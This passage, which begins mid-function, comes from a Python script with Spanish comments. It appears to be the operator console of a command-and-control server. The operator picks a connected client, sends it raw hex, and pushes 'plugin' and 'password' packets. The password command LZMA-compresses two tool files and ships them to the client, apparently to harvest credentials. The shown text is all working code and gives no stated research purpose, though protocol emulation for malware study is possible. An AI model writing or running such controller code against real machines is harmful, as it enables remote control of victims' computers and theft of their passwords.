                    sub = int(parts[2])

                    pkt_guid = None
                    raw_args = []
                    for t in parts[3:]:
                        if t.startswith("guid:"):
                            pkt_guid = UUID(t[5:])   # GUID del header, NO del object[]
                        else:
                            raw_args.append(t)

                    payload = build_plugin_payload(cmd_name, sub, raw_args)

                    # MISMO empaquetado que build 0 4 guid:<uuid>:
                    #   cmd=0, subtipo=4, guid=<uuid>
                    # pero el cuerpo es el object[] del plugin.
                    blob = c.send_packet(0, 4, [payload], guid=pkt_guid)
                    print(f"[+] Plugin packet cmd={cmd_name}"
                          f"({PLUGIN_CMD_NAMES[cmd_name.lower()]}) sub={sub} "
                          f"guid={pkt_guid} payload={payload.hex()} ({len(blob)} B)")
                except Exception as e:
                    print(f"[!] Error: {e}")
                continue

            if cmd == "password":
                if SERVER.current is None or SERVER.current not in SERVER.clients:
                    print("[!] No hay cliente seleccionado (use <id>)")
                    continue
                if len(parts) < 3:
                    print("Uso: password <sub> [guid:<uuid>] tool:<f1> tool:<f2> [i:<limite>]")
                    continue
                c = SERVER.clients[SERVER.current]
                try:
                    sub = int(parts[2])

                    pkt_guid = None
                    tool_paths = []
                    limite = 0
                    for t in parts[3:]:
                        if t.startswith("guid:"):
                            pkt_guid = UUID(t[5:])
                        elif t.startswith("tool:"):
                            tool_paths.append(t[5:])
                        elif t.startswith("i:"):
                            limite = int(t[2:])
                        else:
                            print(f"[!] Token no reconocido: {t!r}")

                    if len(tool_paths) < 2:
                        print("[!] Se necesitan 2 tools (tool:<f1> tool:<f2>)")
                        continue

                    tool1 = lzma_compress(open(tool_paths[0], "rb").read())
                    tool2 = lzma_compress(open(tool_paths[1], "rb").read())
                    print(f"[+] tool1: {tool_paths[0]} -> {len(tool1)} B LZMA")
                    print(f"[+] tool2: {tool_paths[1]} -> {len(tool2)} B LZMA")

                    payload = build_password_payload(sub, tool1, tool2, limite)
                    blob = c.send_packet(0, 4, [payload], guid=pkt_guid)
                    print(f"[+] Password packet sub={sub} guid={pkt_guid} "
                          f"limite={limite} payload={len(payload)} B ({len(blob)} B en wire)")
                except Exception as e:
                    print(f"[!] Error: {e}")
                continue

            # cualquier otra línea: hex a enviar tal cual
            if SERVER.current is None or SERVER.current not in SERVER.clients:
                print("[!] No hay cliente seleccionado (use <id>)")
                continue
            c = SERVER.clients[SERVER.current]
            try:
                blob = bytes.fromhex(line)
            except ValueError:
                print("[!] Hex inválido")
                continue
            try:
                c.send_raw(blob)
                print(f"[+] Enviados {len(blob)} bytes a C{c.id}")
            except Exception as e:
                print(f"[!] Error: {e}")
    except KeyboardInterrupt:
        pass
    finally:
        print("\n[+] Cerrando...")
        for c in list(SERVER.clients.values()):
            try: c.sock.close()
            except: pass
        SERVER.sock.close()


if __name__ == "__main__":
    main()
